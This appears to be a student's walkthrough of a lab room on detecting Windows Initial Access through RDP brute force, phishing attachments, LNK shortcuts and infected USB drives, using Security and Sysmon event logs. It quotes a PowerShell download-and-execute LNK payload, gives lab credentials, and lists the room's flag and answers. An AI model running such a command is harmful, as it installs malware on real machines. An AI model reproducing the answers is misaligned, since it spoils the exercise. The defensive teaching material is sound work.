# Windows Threat Detection 1

Explore common Initial Access methods on Windows and learn how to detect them.

## Task 1: Introduction

### 🎯 1. Introduction and Learning Objectives

After getting acquainted with logging events in Windows in **Windows Logging for SOC**, in this room you apply that knowledge in practice. The focus is on common **Initial Access** and **Discovery** techniques and on how each of them is detected using only Windows event logs the most common log source for real SOC teams.

* **Learning Objectives:**
* Exploring how attackers access and breach Windows machines.
* Getting acquainted with common Initial Access techniques through real-world examples.
* Practicing detection of each technique using Windows event logs.



### 📋 2. Prerequisites

Before diving deeper into the tasks, these are the key basics expected:

* Completed **Windows Logging for SOC** room.
* Understanding the concept of MITRE tactics and techniques (MITRE ATT&CK tactics such as **Initial Access** and **Discovery**).
* Familiarity with basic Windows processes, especially `explorer.exe` (which is usually the parent process for programs started by the user through the graphical interface).
* Readiness for deeper analysis of threat detection on Windows.

### 🖥️ 3. Lab Access and Credentials

Before continuing further, you need to start the lab machine:

1. Click the `Start Lab Machine` button.
2. The virtual machine (`VM`) will open in split view and will take about 2 minutes to load completely. If it is not visible, click `Show Split View` at the top of the page (the current status in the description is `Status:Off`).
3. Alternatively, if you are connecting from your own machine connected to VPN, you use the following details for `RDP`:
* **Username:** `Administrator`
* **Password:** `Secure!`
* **IP address:** `MACHINE_IP` (replaced with the specific IP address of the started machine)
* **Connection via:** `RDP`



---

### 🧩 5. Practical Notes on Working with Windows Event Logs (SOC, Red Team, and DFIR)

* **Why `explorer.exe` is so important during Initial Access:** When a user double-clicks a document, archive, shortcut, or executable file in File Explorer, the process often standing behind that originates from `explorer.exe`. Conversely, when a malicious document (Office, PDF, archive, browser download, or script) launches PowerShell, `cmd.exe`, `mshta.exe`, `wscript.exe`, or `rundll32.exe`, the process tree (`parent → child process`) and Event ID logs become a strong signal for analysis.
* **Quick PowerShell commands for reviewing logs in a Windows lab (if checking directly on the machine):**
* Overview of recent logs in Security or Sysmon / PowerShell:
```powershell
Get-WinEvent -LogName Security -MaxEvents 20 | Format-Table TimeCreated, Id, Message -Wrap

```


* Filtering by a specific Event ID (for example `4688` for process creation, if enabled):
```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} -MaxEvents 15

```




* **SOC / Blue Team perspective:** In a real SOC shift, many detections start without EDR on every host just with well-configured Windows Event Logs (`Security`, `System`, `PowerShell Operational`, `Sysmon` if present). Tracking parent-child processes, command lines, and user/logon context helps quickly distinguish normal user work from Initial Access and Discovery.
* **Red Team / Pentester perspective:** During simulation of Initial Access and Discovery (within permitted scope), every step from opening a file/script to executing commands for system discovery leaves traces in Windows event logs. Understanding those traces helps see what exactly falls onto the SOC radar.
* **DFIR perspective:** During forensic analysis of a host, Windows event logs enable reconstructing the timeline: when initial access arrived (`Initial Access`), which processes and user accounts were involved, and which Discovery commands or checks were executed afterward.

---

## Task 2: Intro to Initial Access

### 🏙️ 1. What Is Initial Access?

Imagine the cyber world as a big city filled with skyscrapers and small apartments, each protected with its own front door. Now imagine threat actors as criminals wandering the streets at night:

* Some pick the lock of a specific office for weeks.
* Others pound on doors with brute force.
* And some simply check all doors across the city until they find one left open by mistake.

Regardless of what the ultimate goal is, the attacker's first step is to get through the front door and the moment the attacker successfully enters is known as **Initial Access**. In this task, Initial Access methods are divided into two main groups: those that require an **exposed service** and those that rely on **human interaction**.

### 🌐 2. Exposed Services

Putting a Windows server directly on the internet is a common task for IT teams:

* Corporate websites require an open HTTP port to display content.
* A mail server cannot handle emails without an active SMTP port.
* IT administrators need RDP for remote management of the machine.

However, every exposed service carries serious security risks. Within a few minutes, an exposed system can be scanned by automated bots looking for open ports, weak passwords, or unpatched vulnerabilities and if something isn't protected well enough, attackers will seize the opportunity.

This group in the text is illustrated with the following MITRE ATT&CK techniques:

* **`T1133` / External Remote Services:** Attackers look for exposed `RDP` / `VNC` / `SSH` services with weak passwords to gain remote access to the machine.
* **`T1190` / Exploit Public-Facing Application:** Attackers look for misconfigured or vulnerable websites and applications.

### 🧑‍💻 3. User-Driven Methods

How can a laptop get infected if it is not directly exposed to the internet? Indeed, if you don't help attackers yourself, it is very hard to infect a laptop. But people often help them by:

* clicking malicious links,
* opening/starting phishing attachments,
* using pirated software,
* taking/plugging in unknown USB devices, and so on.

Because people are still the weakest link in cybersecurity, and Windows is the most popular operating system for user workstations, as a SOC analyst you will very frequently encounter such user-driven alerts for Initial Access on Windows.

These methods are covered by the following MITRE ATT&CK techniques:

* **`T1566` / Phishing:** Attackers use various phishing techniques, tricking users into running the malware themselves.
* **`T1091` / Removable Media:** Attackers infect a USB device and hope users will use it on multiple computers.

### 📉 4. Usage by Threat Actors

Some methods for Initial Access become more popular while others decline, and there are many good reports on modern trends (for example **Mandiant M-Trends 2025**). Still, as a SOC analyst you should know that attackers will take any chance to make a breach. For example, major ransomware groups like **Medusa** or **Akira** have used all described techniques at least once in their campaigns.

### ✅ 5. Answers to Questions from Task 2

#### ❓ Question 1

Which MITRE technique ID describes Initial Access via a vulnerable mail server?

* **Answer:** `T1190` (*Exploit Public-Facing Application* a vulnerable publicly accessible service/application such as an exposed mail server / web application).

#### ❓ Question 2

Which Initial Access method relies on a user opening a malicious email attachment?

* **Answer:** `Phishing` (technique `T1566` — the user is tricked into opening/starting a malicious attachment from an email themselves).

---

### 🧩 6. How This Looks in Practice (SOC, Red Team, and DFIR)

* **SOC / Blue Team perspective:** When you see an Initial Access alert on Windows, first ask yourself: did entry come through an exposed service (for example failed/successful RDP logons or exploitation of a public service) or through a user action (opened phishing attachment, downloaded browser file, USB medium) that then started a suspicious process under `explorer.exe` or a mail/browser application.
* **Red Team / Pentester perspective:** During the initial access phase in an authorized simulation, attackers always choose between externally exposed surfaces (misconfigurations, weak credentials, vulnerable applications) and user-driven paths (attachments, links, removable media) when the perimeter is closed or well segmented.
* **DFIR perspective:** During forensic analysis, the difference between remote service / public-facing exploit and user-driven access is key to the root cause of the incident: with user-driven access there are often traces in browser history/downloads, email/attachment artifacts, `LNK`/`Zone.Identifier` or USB logs before the first malicious process appears, whereas with an exposed service the focus is on network connections, authentication, and vulnerable services.

---

## Task 3: Initial Access via RDP

### ⚠️ 1. Risks of Exposed RDP

As a SOC analyst, you should know that if you expose RDP directly to the internet and set a weak password like `"12345678"`, your host will be breached in just a few days. However, not everyone understands the security risks of exposed RDP:

* According to **Censys Search**, there are currently over `5,000,000` machines with RDP enabled, and many of them are already under the control of attackers.
* The problem is so widespread that defenders often call RDP *"Ransomware Deployment Protocol"*, emphasizing how often an RDP breach leads directly to a ransomware attack.

### 🕵️ 2. Scenario and Detecting RDP Breach

In the lab scenario, the IT administrator exposed RDP on a production server so they could access it from home over the weekend. Credentials were set to `Administrator:Summer2025`. Then, in just a few hours, the following phases occurred, which we can trace in the logs via Event Viewer (in the file `C:\Users\Administrator\Desktop\Practice\RDP Case\RDP-Security.evtx` — in the text it is also written as `C:\Users\Desktop\Administrator\Practice\RDP Case\RDP-Security.evtx`):

| Step (#) | Step of Attack | Detection Opportunity |
| --- | --- | --- |
| **`1`** | **Network Scan:** Botnet scans our IP address and detects an exposed RDP port | `N/A`. Network attacks are outside the scope of this room |
| **`2`** | **RDP Brute Force:** The botnet starts brute force with common usernames (`Administrator`, `admin`, `support`, etc.) | Open Security logs and filter for failed logons (`Event ID 4625`). Filter for logon types `3` and `10`, which mean remote logons. Filter for logons from external IP addresses (using the `Source IP` / `Source Network Address` field). With that you have detected a potential RDP brute force |
| **`3`** | **Initial Access via RDP:** After about 100 attempts, the botnet guesses the right password and enters the system | Continue with the list from the previous step. Change the filter to `Event ID 4624` (successful logons). Check under which account the logon was made. Now you know which account was used for Initial Access |
| **`4`** | **Further Malicious Actions:** Two hours after the breach, the attacker logs on via RDP and browses the Desktop | Continue with the list from the previous step. Filter for logon type `10`, which indicates an interactive RDP logon. Copy the `Logon ID` field from the logon event. Open Sysmon logs and search for events with the same `Logon ID`. You will see all processes started by the attacker via RDP |

#### How to open the `.evtx` file in Event Viewer

1. Open Event Viewer (`eventvwr.msc`) on the VM machine.
2. In the right menu (`Actions`), click `Open Saved Log...`.
3. Point to `C:\Users\Administrator\Desktop\Practice\RDP Case\RDP-Security.evtx`.
4. Use `Filter Current Log...` to filter by Event ID (`4625` or `4624`), and in the `XML` or `General` tab check the fields for `Logon Type`, `TargetUserName` (`Account Name`), `IpAddress` (`Source Network Address`), and `Workstation Name`.

### 🧾 3. Logging Brute Force

It is not hard to notice exposed RDP just from Security logs: if you assign a public IP address to a server, turn off the firewall, enable RDP, and wait about an hour, you will see logs similar to the image with multiple failed logons per second indicating a brute force attack. Botnets around the world will immediately start attacking the server, generating hundreds of `4625` events that you will not miss.

* **Important note:** RDP can also be breached without brute force if attackers already know the credentials beforehand — but that is a topic for another room.

### ✅ 4. Guidelines for Questions in Task 3

Since the analysis is done directly on `RDP-Security.evtx` in your VM machine, here is how to confirm each answer from the logs:

1. **Which user seems to be most actively brute-forced by botnets?**
* **How to check:** Filter for `Event ID 4625` (with `Logon Type` `3` or `10` / external IP addresses) and compare the username (`Account Name` / `TargetUserName`) with the highest number of failed attempts (in the scenario accounts like `Administrator`, `admin`, `support` are mentioned, and in Event Viewer in Statistics / Filter or with PowerShell you can see which account has overwhelmingly the most `4625` events).
* **Answer:** `Administrator`

<img width="1254" height="806" alt="administrator" src="https://github.com/user-attachments/assets/ab300d0f-fd5d-4b55-9a60-589a91c09e56" />

---

2. **Which IP managed to breach the host via RDP (Logon Type 10)?**
* **How to check:** Change the filter to `Event ID 4624` with `Logon Type 10` (`RemoteInteractive` — interactive RDP session) and check the source IP address (`Source Network Address` / `IpAddress`) on the successful logon with the breached user (`Administrator`).
* **Answer:** `203.205.34.107`

<img width="1252" height="801" alt="logon type 10 ip " src="https://github.com/user-attachments/assets/3528997f-7c74-4c0d-bc6c-51b0e72f0ec2" />

---

3. **Can you get the real Workstation Name (hostname) of the threat actor?**
* **How to check:** Look at the `Workstation Name` field in the `4624` (or `4625`) event for the RDP session. Often attackers send a fake, generated, or empty/altered workstation name so carefully check what is in the field in Event Viewer and whether it looks like a real hostname or a spoofed/generated value from the attacker's tool.
* **Answer:** `DESKTOP-QNBC4UU`

<img width="1257" height="817" alt="workstationname attacker q3 t1" src="https://github.com/user-attachments/assets/03823edc-ddea-430f-8e8a-c24f2a06ac9a" />

---

### 🧩 5. Practical Notes (SOC, Red Team, and DFIR)

* **Useful PowerShell command for quick review of `.evtx` (if you want additional confirmation):**
```powershell
$path = "C:\Users\Administrator\Desktop\Practice\RDP Case\RDP-Security.evtx"
Get-WinEvent -Path $path -FilterXPath "*[System[(EventID=4625 or EventID=4624)]]" |
  ForEach-Object {
    $xml = [xml]$_.ToXml()
    $data = @{}
    foreach ($d in $xml.Event.EventData.Data) { $data[$d.Name] = $d.'#text' }
    [PSCustomObject]@{
      Time        = $_.TimeCreated
      EventID     = $_.Id
      LogonType   = $data['LogonType']
      TargetUser  = $data['TargetUserName']
      IpAddress   = $data['IpAddress']
      Workstation = $data['WorkstationName']
      LogonId     = $data['TargetLogonId']
    }
  } | Format-Table -AutoSize

```


* **SOC / Blue Team perspective:** In real work, massive `Event ID 4625` with `Logon Type 10` (or `3`) from external IP addresses is a classic sign of external brute force / credential stuffing. When you see `Event ID 4624` (`Logon Type 10`) from the same source or for the same account, that immediately changes the status from *"attack attempt"* to *"potential successful breach"* and requires immediate triage and correlation with Sysmon / process execution logs via `Logon ID`.
* **Red Team / Pentester perspective:** When testing externally exposed services (with permission), weak or predictable passwords (like `Summer2025` or `12345678`) on RDP are a fast entry point, but every brute force attempt leaves a loud trace in Security logs (`4625`), showing how important protections like MFA, NLA, account lockout/rate-limiting, and avoiding direct RDP on the internet without VPN are.
* **DFIR perspective:** During forensic reconstruction of an RDP incident, `Logon ID` is the key link between authentication events (`4624` in Security) and the attacker's subsequent activities (such as opening files, starting processes, or browsing the Desktop two hours later). Also, `Workstation Name` in logs can be spoofed by the attacker's client, so it should not be blindly treated as the real name of their computer without additional confirmation.

---

## Task 4: Initial Access via Phishing

> When emails are sent to a target(s) purporting to be from a trusted entity to lure individuals into providing sensitive information.

### 📊 1. Current State of Phishing

Phishing attacks continue to be a serious threat because they cannot be mitigated as easily as blocking RDP access. If users have internet access, sooner or later they will bring malware onto their laptops, completely bypassing the firewall.

According to the **HoxHunt Phishing Trends Report for 2025**, phishing attacks have increased `41` times since the emergence of ChatGPT in `2022`. Even more, the success rate of these campaigns remains high meaning users still fall for them. In this task the focus is on two phishing techniques that lead to a Windows breach: **malicious binaries** and **LNK attachments**.

### ⚙️ 2. Binary Attachments

In Windows there are many executable extensions. While most people know not to open untrusted `.exe` files, they are usually less careful toward `.com`, `.scr`, or `.cpl` files even though all of them can contain malware inside. For example, users can very easily open an attached file `tryhatme.com` thinking it is a link to a meeting invitation, rather than an executed malware binary file.

The situation is even harder because Windows hides known file extensions by default, meaning the file `program.exe` will show to you only as `program`. Attackers often abuse this by naming their viruses like `invoice.pdf.exe` or `cat.png.com` and changing icons to match the theme:

* **Hidden known extensions (`invoice.pdf.exe`):** In File Explorer it looks like a legitimate PDF file when extensions are hidden.
* **`.COM` malware when extensions are shown (`tryhatme.com`):** Looks like a website name or link.

### 🔗 3. LNK Attachments

> Files with a .lnk file extension refers to "link files" or "desktop shortcuts". These files are often used to point to a file or folder from another location, making it convenient to access frequently used files and folders.

To avoid detection from antivirus (`AV`),

> Antivirus software is a program or set of programs that are designed to prevent, search for, detect, and remove software viruses, and other malicious software like worms, trojans, adware, and more.

attackers sometimes prefer to attach PowerShell, Visual Basic, or BAT scripts instead of classic binary files. A popular way for scripts to look trustworthy is to hide behind `.lnk` shortcuts (`LNK shortcuts`) the same files you have on the Desktop and that point to real executable files somewhere in `Program Files`.

* **Example from the text (`Discounts.zip` → `Visit Our Website!.lnk`):** Imagine receiving an email from a local computer store announcing big discounts and asking you to review the details in an attached archive. `Discounts.zip` contains two files: a PDF (discount poster) and a shortcut to the website (`Visit Our Website!.lnk`). When you click the shortcut, instead of a legitimate site, a PowerShell command starts.
* **How to check what an `.lnk` file hides:** Right-click the `.lnk` file → `Properties` → `Shortcut` tab, where in the `Target` field an arbitrary command can sit, and the icon can also be changed (`Change Icon`).
* **Example with RemcosRAT:** The case in the text downloads and executes a simplified version of **RemcosRAT** (malware used in many attacks against large companies and government agencies). In the LNK payload example:
* `powershell.exe -c ...`
* `(New-object System.Net.WebClient).DownloadFile('[https://breacheddomain.thm/FILTERED/r.exe','C](https://breacheddomain.thm/FILTERED/r.exe','C):\ProgramData\r.exe');` downloads the next stage of the malware into `C:\ProgramData\r.exe`.
* `start C:\ProgramData\r.exe;` — starts the downloaded malware (`RemcosRAT`).



### 📂 4. Lab Path and Guidelines for Questions in Task 4

The three examples of phishing attachments are located on the VM machine in:
`C:\Users\Administrator\Desktop\Practice\Phishing Case 1-3`

Here is how to arrive at the answers for each question on the machine:

1. **Run the [www.skype.com](https://www.skype.com) file from the Phishing Case 1 folder, which flag do you get?**
* Open the folder for Phishing Case 1 in `C:\Users\Administrator\Desktop\Practice\Phishing Case 1-3` and run the file `[www.skype.com](https://www.skype.com)` to see the displayed flag in the format `THM{...}` (or the corresponding format of the room).
* **Answer:** `THM{misleading_extension}`


2. **From which URL does the malicious LNK download the next stage malware?**
* In Phishing Case 2, check the `.lnk` file first extract and on the `Official website` file right-click (via `Properties → Shortcut → Target`).
* **Answer:** **`http://wp16.hqywlqpa.thm:8000/cgi-bin/f`**

<img width="1317" height="827" alt="url downlad " src="https://github.com/user-attachments/assets/3de65a06-1805-4fee-942a-20e982adcd36" />

---

3. **What is the name of the double-extension file you see there?**
* In Phishing Case 3, enable showing extensions in File Explorer (`View → Show → File name extensions`) so the real final extension is not hidden from you, and look at the exact name of the file with two extensions (`double extension`, for example something like `.pdf.exe` or similar).
* **Answer:** `best-cat.jpg.exe`

<img width="1313" height="584" alt="jpg exe doble extension" src="https://github.com/user-attachments/assets/52ac60ca-c48c-4e77-afdf-1cf282b66c05" />

---

### 🧩 5. Practical Notes (SOC, Red Team, and DFIR)

* **Enabling extensions in File Explorer (use when analyzing suspicious files):**
* In Windows 11 File Explorer: `View → Show → File name extensions` (and in Windows 10: `View` tab → check `File name extensions`).


* **Checking LNK Target via PowerShell (without accidentally starting the shortcut):**
```powershell
$lnk = Get-ChildItem "C:\Users\Administrator\Desktop\Practice\Phishing Case 1-3" -Filter "*.lnk" -Recurse | Select-Object -First 1
$sh = New-Object -ComObject WScript.Shell
$sc = $sh.CreateShortcut($lnk.FullName)
[PSCustomObject]@{
  FileName  = $lnk.Name
  Target    = $sc.TargetPath
  Arguments = $sc.Arguments
  Icon      = $sc.IconLocation
} | Format-List

```


* **SOC / Blue Team perspective:** During phishing analysis on Windows, watch a combination of process tree and command line for example `explorer.exe` or `outlook.exe` / `chrome.exe` starting `powershell.exe`, `cmd.exe`, `mshta.exe`, or a `.com` / `.scr` binary file, especially when PowerShell calls `DownloadFile`, `Invoke-WebRequest`, `Net.WebClient`, or writes executable files into directories like `C:\ProgramData` or `AppData`.
* **Red Team / Pentester perspective:** During phishing simulation (with permission), operators often use double extensions, hidden extensions, `.com`/`.scr` binary files, or `.lnk` files calling living-off-the-land binaries (`LOLBins`) like `powershell.exe` to avoid early detection and drop a payload like RemcosRAT.
* **DFIR perspective:** During forensic analysis of such a case, it is important to preserve and review the attachment itself (`.zip`, `.lnk`, `.com`, `.exe`), Windows Prefetch / Recent / LNK artifacts, Sysmon / Security logs for processes and network connections, as well as files dropped into `C:\ProgramData` or user folders with their timestamps and hashes.

---

## Task 5: Continuing Phishing Topic

### 📥 1. Detecting Malicious Download

Hunting malicious downloads is relatively simple if you know how the victim sees the process. First, the user uses a web browser or desktop application to open a phishing attachment. In the simplest case it would be a direct download of `.exe` malware, but much more often you will see an archived attachment like `.zip` or `.rar` containing the malware. In such cases Sysmon can significantly help detect every phase of the attack.

### 🔗 2. Sysmon Event Chain for a Double-Extension Attachment

The text describes the following four-step process and file chain:

* **`#1.` Sysmon Event ID 1 (Process Create)** — The web browser starts:
* `Image`: `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`
* `ParentImage`: `C:\Windows\Explorer.EXE`


* **`#2.` Sysmon Event ID 11 (FileCreate)** — A file (most often an archive) appears in `Downloads`:
* `Image`: `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`
* `TargetFilename`: `C:\Users\User\Downloads\invoice.zip*`


* **`#3.` Sysmon Event ID 11 (FileCreate)** — Optionally, the user extracts the files into a folder:
* `Image`: `C:\Windows\Explorer.EXE` (or `C:\Program Files\7-Zip\7zG.exe`)
* `TargetFilename`: `C:\Users\User\Downloads\invoice.pdf.exe`


* **`#4.` Sysmon Event ID 1 (Process Create)** — The user double-clicks the extracted file:
* `Image`: `C:\Users\User\Downloads\invoice.pdf.exe`
* `ParentImage`: `C:\Windows\Explorer.EXE`



In summary: MS Edge starts, `Invoice.zip` is downloaded, `invoice.pdf.exe` is extracted, and then `invoice.pdf.exe` starts.

### 🧩 3. Notes on LNK Attachments

Unlike binary files, `.lnk` files have a very interesting and important property: they leave little execution trace.

In the example from the text, a user downloads an `.lnk` file that looks like a shortcut for Google Chrome, but actually executes a PowerShell payload. After the user starts the shortcut:

* Windows Explorer reads the `Target` field from the LNK file and it looks like `explorer.exe` directly starts PowerShell.
* However, you can tell whether it really is LNK phishing or another vector if you look for preceding file creation events `.lnk` files must have previously appeared somewhere in `Downloads` (for example `Event ID 11` for creating an `.lnk` file, and then `Event ID 1` for PowerShell with parent `explorer.exe`).

### 📂 4. Lab Path and Guidelines for Questions in Task 5

In this task you investigate the third phishing case via the Sysmon logs at the path:
`C:\Users\Administrator\Desktop\Practice\Phishing Case 3\Phishing-Sysmon.evtx`
*(Open the file in Event Viewer via `Open Saved Log...` or analyze it with PowerShell).*

1. **Which file did the user download via the web browser?**
* Look for Sysmon `Event ID 11` (`FileCreate`) — I went with `Find`, wrote `.zip`, and went to `next` and found the downloaded `.zip` file.
* **Answer:** `C:\Users\Administrator\Downloads\top-cats.zip`

<img width="1221" height="806" alt="zip find " src="https://github.com/user-attachments/assets/f9fbb2a0-2340-4293-a30a-cf7f57c044df" />

---

2. **In which folder did the user unarchive the suspicious file?**
* Look at the next Sysmon `Event ID 11` (`FileCreate`) events when the archive is extracted and see the path of the folder where the suspicious file with double extension is extracted.
* **Answer:** `C:\Users\Administrator\Pictures`

<img width="1237" height="798" alt="unzip place pictures" src="https://github.com/user-attachments/assets/3193229e-ce25-49e4-be62-29aec9947711" />

---

3. **What is the process ID of the launched phishing malware?**
* Look for Sysmon `Event ID 1` (`Process Create`) for the started malicious file with double extension and read its `ProcessId` (in the `XML`/event details).
* **Answer:** `5484`

<img width="1301" height="819" alt="ID process " src="https://github.com/user-attachments/assets/a51c553f-3de9-4664-9ca0-3e50d09425d0" />

---

4. **Finally, which malicious domain did the malware try to connect to?**
* `Event ID 22` DNS query
* **Answer:** `rjj.store`

<img width="1279" height="788" alt="dns rij store" src="https://github.com/user-attachments/assets/4c78b931-63ab-41c2-a891-c3f08af1a444" />

---

### 🛠️ 5. Practical Notes and PowerShell Help (SOC, Red Team, and DFIR)

* **Useful PowerShell command for quick review of processes (1), network connections (3), and file creations (11) from `Phishing-Sysmon.evtx`:**
```powershell
$path = "C:\Users\Administrator\Desktop\Practice\Phishing Case 3\Phishing-Sysmon.evtx"
Get-WinEvent -Path $path -FilterXPath "*[System[(EventID=1 or EventID=3 or EventID=11)]]" |
  ForEach-Object {
    $xml = [xml]$_.ToXml()
    $data = @{}
    foreach ($d in $xml.Event.EventData.Data) { $data[$d.Name] = $d.'#text' }
    [PSCustomObject]@{
      Time              = $_.TimeCreated
      EventID           = $_.Id
      ProcessId         = $data['ProcessId']
      Image             = $data['Image']
      ParentImage       = $data['ParentImage']
      TargetFilename    = $data['TargetFilename']
      DestinationIp     = $data['DestinationIp']
      DestinationHost   = $data['DestinationHostname']
      DestinationPort   = $data['DestinationPort']
    }
  } | Format-Table -AutoSize

```


* **SOC / Blue Team perspective:** In Sysmon, the chain `Event ID 1` (browser) → `Event ID 11` (downloaded archive/file in `Downloads`) → `Event ID 11` (extracted file with double extension or `.lnk`) → `Event ID 1` (started file/script) → `Event ID 3` (outbound connection to domain/IP) gives a very clear story. For `.lnk` vectors, the key check is whether there was previously an `Event ID 11` with an `.lnk` extension and then `Event ID 1` where `explorer.exe` launches `powershell.exe` / `cmd.exe` / `mshta.exe`.
* **Red Team / Pentester perspective:** During phishing simulation (within permitted scope), packaging a payload in an archive or using an `.lnk` with `explorer.exe` as the parent process of PowerShell is used to bypass basic user caution and blend traffic with normal Windows activity yet Sysmon events for file creation, processes, and network connections still leave clear detection points.
* **DFIR perspective:** During forensic analysis of a phishing incident, joining `Event ID 11` (`TargetFilename` and timestamp), `Event ID 1` (`ProcessId`, `CommandLine`, `ParentImage`), and `Event ID 3` (`DestinationHostname`, `DestinationIp`, `DestinationPort`) allows precisely determining what was downloaded, where it was extracted, when it was executed, and which infrastructure domain it communicated with.

* ## Task 6: Initial Access via USB

### ⚠️ 1. Risks of Removable Media

Although some may think that the days of infected USB flash drives are long gone and that cloud services have completely replaced them, attackers do not agree with that which is confirmed by attacks like **Camaro Dragon** or **Raspberry Robin**.

Even more, Initial Access via an infected USB bypasses the firewall, similar to phishing, and can start the attack chain even without internet access, as well as continue spreading without user interaction.

### 📦 2. USB Delivery Case

Imagine you work at **TryHatMe Inc.** and receive a package with a fancy cap and a USB labeled *"A gift from HR"*. You plug it into a computer, a harmless GIF appears, and you call HR to thank them for the gift. But by the time HR realizes what you're talking about, the malware from the USB has already spread on your laptop (*Real-World Case*).

### 🖨️ 3. Print Service Case

Another common scenario involves third parties, such as a **print service**. Suppose you go there and hand over your USB to print a document. Their system, already infected with a worm, transfers the malware onto your flash drive. Then you bring the malware back to your home computer and the infection chain continues (*Real-World Story*).

### 🔎 4. Detecting an Infected USB

Although there are many advanced techniques for how malware from a USB starts automatically as soon as the flash drive is plugged in, most cases happen simply because the user starts the malware themselves. For example:

* The malware hides all legitimate files on the USB and creates a malicious `RECOVERY.lnk` file.
* The malware creates a binary file `Photos.exe` and changes its icon to look like an ordinary folder.
* The malware creates copies with a double extension of all files, such as `photo_2024_1_12.jpg.exe`.

Interestingly, detecting Initial Access via USB looks very similar to phishing attachments: because both methods rely on the user starting a malicious binary file through a graphical interface (`explorer.exe`), it can be harder to see exactly how the attack started. However, in some cases you can find proof of execution from external drives, such as for example `E:\malware.exe`. USB usually shows up as `D`, `E`, and `F` letters (`USB obicno se pokazuva kako D , E i F bukvi.`).

### 📂 5. Lab Path and Guidelines for Questions in Task 6

In this task you investigate the typical attack chain via USB using the Sysmon logs at the path:
`C:\Users\Administrator\Desktop\Practice\USB Case\USB-Sysmon.evtx`
*(Open the file in Event Viewer via `Open Saved Log...` or analyze it with PowerShell).*

1. **Which USB file was launched by the user?**
* Look for Sysmon `Event ID 1` (`Process Create`) where `Image` points to an executable file from an external/USB drive (for example with a drive letter other than `C:`, such as `D:\...`, `E:\...`, `F:\...`, etc.) and `ParentImage` is `explorer.exe`.
* You can also via the `Find` tool on the right side write `USB` (`Mozes i preku Find alatkata od desna strana da napises USB`).
* **Answer:** `E:\Open Sandisk 4GB USB.exe`

<img width="1336" height="808" alt="USB file " src="https://github.com/user-attachments/assets/aa98c440-7ed8-409a-b3d3-970ecb243c67" />

---

2. **Which suspicious file did the malware drop to the disk? (Format: full path to the file, e.g. C:\file.txt)**
* I found it after up `Event ID 1` in the previous question this is in `Details` in `Event ID 13` Registry value or also via `Event ID 11` File created (`go najdov posle gore Event ID 1 vo prethodnoto prasanje ova e vo Details vo Event ID 13 Registry value ili isto preku Event ID 11  File created`).
* **Answer:** `C:\Users\Public\Documents\winupdate.exe`

<img width="1317" height="805" alt="suspicious file " src="https://github.com/user-attachments/assets/91594d07-feda-4c44-9b86-bf057727efc5" />

---

-*with Find tool:*

<img width="1335" height="795" alt="another answ for USB q2 " src="https://github.com/user-attachments/assets/fceba559-848c-4015-89c8-8a5c5482e7f1" />

---

3. **To which other USB did the malware propagate? (Format: just the letter, e.g. X:)**
* Check the later Sysmon `Event ID 11` (`FileCreate`) or `Event ID 1` (`Process Create`) events associated with the same malware process to see if it writes or starts files on another drive letter (different from the initial USB and from `C:`), then write just the letter with a colon (for example `F:` or similar, according to the log).
* I found it with the `Find` tool on the right side knowing that USB is usually with letters `D`, `E`, and `F`, so I tried with `F:` and filtered (`Jas go najdov so altkata Find od desna strana znaejki deka USB e obicno so bukvite D, E i F pa probav so F: filtrirav.`).
* **Answer:** `F:`

<img width="1326" height="842" alt="another USB" src="https://github.com/user-attachments/assets/915abbb2-395e-48e7-889b-01063de8c08c" />

---

### 🛠️ 6. Practical Notes and PowerShell Help (SOC, Red Team, and DFIR)

* **Useful PowerShell command for quick review of events from `USB-Sysmon.evtx`:**
```powershell
$path = "C:\Users\Administrator\Desktop\Practice\USB Case\USB-Sysmon.evtx"
Get-WinEvent -Path $path -FilterXPath "*[System[(EventID=1 or EventID=11)]]" |
  ForEach-Object {
    $xml = [xml]$_.ToXml()
    $data = @{}
    foreach ($d in $xml.Event.EventData.Data) { $data[$d.Name] = $d.'#text' }
    [PSCustomObject]@{
      Time           = $_.TimeCreated
      EventID        = $_.Id
      ProcessId      = $data['ProcessId']
      Image          = $data['Image']
      ParentImage    = $data['ParentImage']
      CommandLine    = $data['CommandLine']
      TargetFilename = $data['TargetFilename']
    }
  } | Format-Table -AutoSize

```


* **SOC / Blue Team perspective:** During analysis of USB Initial Access, combine monitoring of Sysmon events (`Event ID 1` for starting from a removable drive and `Event ID 11` for drop to disk or spreading to other drives) with Windows system logs for plugging in devices (such as `Microsoft-Windows-Kernel-PnP` / `DriverFrameworks` / `Event ID 6416` if enabled) so you know when exactly the medium was plugged in.
* **Red Team / Pentester perspective:** During simulation of removable media (within permitted scope), tricking with icons, hidden files, double extensions, or `.lnk` shortcuts is used to get the user on first click to launch the payload but as soon as the process starts writing to the local disk or to other drives, more Sysmon traces are created that SOC detects.
* **DFIR perspective:** During forensic analysis of a USB infection, three points are key: (1) which file and from which drive was launched (`Event ID 1`), (2) which files were dropped onto the local system (`Event ID 11` + timestamps and hashes), and (3) whether the worm / malware spread to other removable media (other drive letters in `Event ID 11` / `Event ID 1`), which is important for assessing lateral/removable spread across multiple hosts.

---

## Task 7: Conclusion

### 🌟 1. Conclusion

Knowing common Initial Access methods helps prevent them, and the knowledge you gained for detecting attacks right in their early phases will be invaluable for fast alert triage and timely incident response.

## 📌 2. Key Takeaways

These are the four main points from the room:

* The two most common methods for Initial Access on Windows are **exposed services** and **user-driven attacks**.
* Initial Access via RDP can be easily detected using standard authentication logs (`Event ID 4624` / `4625`).
* User-driven attacks are best detected through **process execution events**, preferably Sysmon events.
* Each method for Initial Access (such as `LNK`) has unique characteristics that are learned through practice.
* `LNK` = Files with a `.lnk` file extension refers to *"link files"* or *"desktop shortcuts"*. These files are often used to point to a file or folder from another location, making it convenient to access frequently used files and folders.



---

## 🧩 4. Summary for Notes (SOC, Red Team, and DFIR)

### Key Artifacts and Event ID Values Covered in the Room

* **Security logs (`RDP-Security.evtx`):** `4625` (failed logon brute force analysis with `Logon Type 3` / `10` and external IP addresses), `4624` (successful logon discovering compromised account, `Logon Type 10` for interactive RDP, and correlating via `Logon ID`).
* **Phishing examples (`Phishing Case 1-3`):** Hidden or double extensions (`.exe`, `.com`, `.scr`, `.cpl`), `.lnk` shortcuts with PowerShell payload (such as RemcosRAT), and analysis of `Phishing-Sysmon.evtx` (`Event ID 1` processes, `Event ID 11` file creation, `Event ID 3` network connections).
* **USB examples (`USB Case` / `USB-Sysmon.evtx`):** Execution from an external drive (`Event ID 1`), files dropped to disk (`Event ID 11`), and propagation to other removable media.

